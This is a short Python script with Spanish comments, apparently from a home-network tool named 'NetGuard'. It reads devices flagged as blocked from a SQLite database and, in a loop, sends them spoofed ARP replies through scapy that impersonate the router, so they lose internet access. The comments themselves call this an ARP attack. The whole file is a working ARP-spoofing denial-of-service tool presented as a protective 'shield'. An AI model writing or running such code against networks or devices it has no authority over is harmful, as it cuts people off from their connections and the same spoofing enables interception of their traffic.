import sqlite3
import scapy.all as scapy
import time

def obtener_dispositivos_bloqueados():
    """Lee la base de datos y busca quién tiene la etiqueta de bloqueado."""
    conexion = sqlite3.connect("netguard.db")
    cursor = conexion.cursor()
    # Buscamos los que están en rojo (estado_bloqueo = 1)
    cursor.execute("SELECT ip_actual, mac_address, alias_dispositivo FROM Dispositivos WHERE estado_bloqueo = 1")
    bloqueados = cursor.fetchall()
    conexion.close()
    return bloqueados

def enviar_paquete_aislamiento(ip_objetivo, ip_router):
    """Lanza el ataque ARP para dejar al objetivo sin internet."""
    # op=2 significa que es una 'Respuesta' ARP. 
    # Le decimos a la IP objetivo que nosotros (psrc) somos el Router.
    paquete = scapy.ARP(op=2, pdst=ip_objetivo, psrc=ip_router)
    # Enviamos el paquete de forma silenciosa
    scapy.send(paquete, verbose=False)

def iniciar_motor_seguridad(ip_router="192.168.1.1"):
    print("\n" + "="*60)
    print(" 🛡️  MOTOR DE BLOQUEO NETGUARD INICIADO (Escudo Activo) 🛡️")
    print("="*60)
    print("[!] Presiona Ctrl+C en cualquier momento para detenerlo.\n")
    
    try:
        while True:
            # 1. Miramos a quién hay que bloquear
            lista_negra = obtener_dispositivos_bloqueados()
            
            if lista_negra:
                for dev in lista_negra:
                    ip_objetivo, mac, alias = dev
                    # 2. Le disparamos el paquete de aislamiento
                    enviar_paquete_aislamiento(ip_objetivo, ip_router)
                    print(f"[X] Bloqueo físico mantenido sobre: {ip_objetivo} ({alias})")
            
            # Repetimos el ataque cada 2 segundos para que no recupere la conexión
            time.sleep(2)
            
    except KeyboardInterrupt:
        print("\n[-] Motor de seguridad apagado. Los dispositivos recuperarán la conexión en breve.")

if __name__ == "__main__":
    # Según tu captura anterior, el router Arcadyan (tu puerta de enlace) es la IP 192.168.1.1
    ip_de_tu_router = "192.168.1.1"
    iniciar_motor_seguridad(ip_router=ip_de_tu_router)